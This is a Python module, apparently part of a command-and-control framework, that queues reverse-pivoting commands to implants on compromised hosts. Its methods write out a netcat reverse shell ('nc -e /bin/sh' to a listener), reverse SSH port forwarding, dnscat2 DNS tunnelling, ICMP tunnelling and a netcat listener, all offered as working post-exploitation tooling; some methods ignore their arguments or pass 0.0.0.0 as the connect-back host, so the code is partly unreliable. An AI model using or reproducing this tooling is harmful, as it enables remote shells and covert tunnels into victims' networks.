"""
Reverse Pivot — Reverse pivoting through implant
"""

import time
import socket
import threading
import logging
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db, pivot_manager


class ReversePivot:
    """
    Reverse pivot module
    
    Methods:
    - Reverse TCP tunnel
    - Reverse HTTP tunnel
    - Reverse SSH tunnel
    - Reverse DNS tunnel
    - Reverse ICMP tunnel
    """
    
    @staticmethod
    def create_tcp(implant_id: str, target: str, port: int,
                   listener_host: str = "0.0.0.0", listener_port: int = 4444) -> Optional[int]:
        """
        Create reverse TCP tunnel
        
        Args:
            implant_id: Beacon ID
            target: Target to connect to
            port: Target port
            listener_host: Listener host
            listener_port: Listener port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reverse_tunnel.exe --connect {target}:{port} --listener {listener_host}:{listener_port}'
        )
    
    @staticmethod
    def create_tcp_linux(implant_id: str, target: str, port: int,
                         listener_host: str = "0.0.0.0", listener_port: int = 4444) -> Optional[int]:
        """
        Create reverse TCP tunnel on Linux
        
        Args:
            implant_id: Beacon ID
            target: Target
            port: Target port
            listener_host: Listener host
            listener_port: Listener port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'nc -e /bin/sh {listener_host} {listener_port} 2>/dev/null &'
        )
    
    @staticmethod
    def create_http(implant_id: str, target: str, port: int,
                    listener_host: str = "0.0.0.0", listener_port: int = 8080) -> Optional[int]:
        """
        Create reverse HTTP tunnel
        
        Args:
            implant_id: Beacon ID
            target: Target
            port: Target port
            listener_host: Listener host
            listener_port: Listener port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'http_reverse_tunnel.exe --connect {target}:{port} --listener http://{listener_host}:{listener_port}'
        )
    
    @staticmethod
    def create_ssh(implant_id: str, target: str, port: int,
                   ssh_host: str, ssh_user: str, ssh_port: int = 22) -> Optional[int]:
        """
        Create reverse SSH tunnel
        
        Args:
            implant_id: Beacon ID
            target: Target
            port: Target port
            ssh_host: SSH host
            ssh_user: SSH user
            ssh_port: SSH port
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'ssh -R {port}:{target}:{port} {ssh_user}@{ssh_host} -p {ssh_port} -N -f'
        )
    
    @staticmethod
    def create_dns(implant_id: str, domain: str, dns_server: str = "8.8.8.8") -> Optional[int]:
        """
        Create reverse DNS tunnel
        
        Args:
            implant_id: Beacon ID
            domain: Domain for DNS tunnel
            dns_server: DNS server
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'dnscat2.exe --dns server={dns_server},domain={domain}'
        )
    
    @staticmethod
    def create_icmp(implant_id: str, target: str) -> Optional[int]:
        """
        Create reverse ICMP tunnel
        
        Args:
            implant_id: Beacon ID
            target: Target host
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'icmp_tunnel.exe --connect {target}'
        )
    
    @staticmethod
    def create_with_listener(implant_id: str, target: str, port: int,
                             listener_port: int = 4444) -> Dict[str, Optional[int]]:
        """
        Create reverse pivot with listener
        
        Args:
            implant_id: Beacon ID
            target: Target
            port: Target port
            listener_port: Listener port
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        
        # Start listener
        results["listener"] = manager.add_task(
            implant_id,
            f'nc -lvnp {listener_port}'
        )
        time.sleep(1)
        
        # Create reverse tunnel
        results["tunnel"] = ReversePivot.create_tcp(implant_id, target, port, "0.0.0.0", listener_port)
        
        return results
    
    @staticmethod
    def stop(implant_id: str) -> Optional[int]:
        """
        Stop reverse pivot
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'taskkill /F /IM reverse_tunnel.exe 2>nul || pkill -f reverse_tunnel'
        )
    
    @staticmethod
    def check(implant_id: str, port: int) -> Optional[int]:
        """
        Check reverse tunnel
        
        Args:
            implant_id: Beacon ID
            port: Port to check
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'netstat -an | findstr ":{port}" || ss -tlnp | grep ":{port}"'
        )
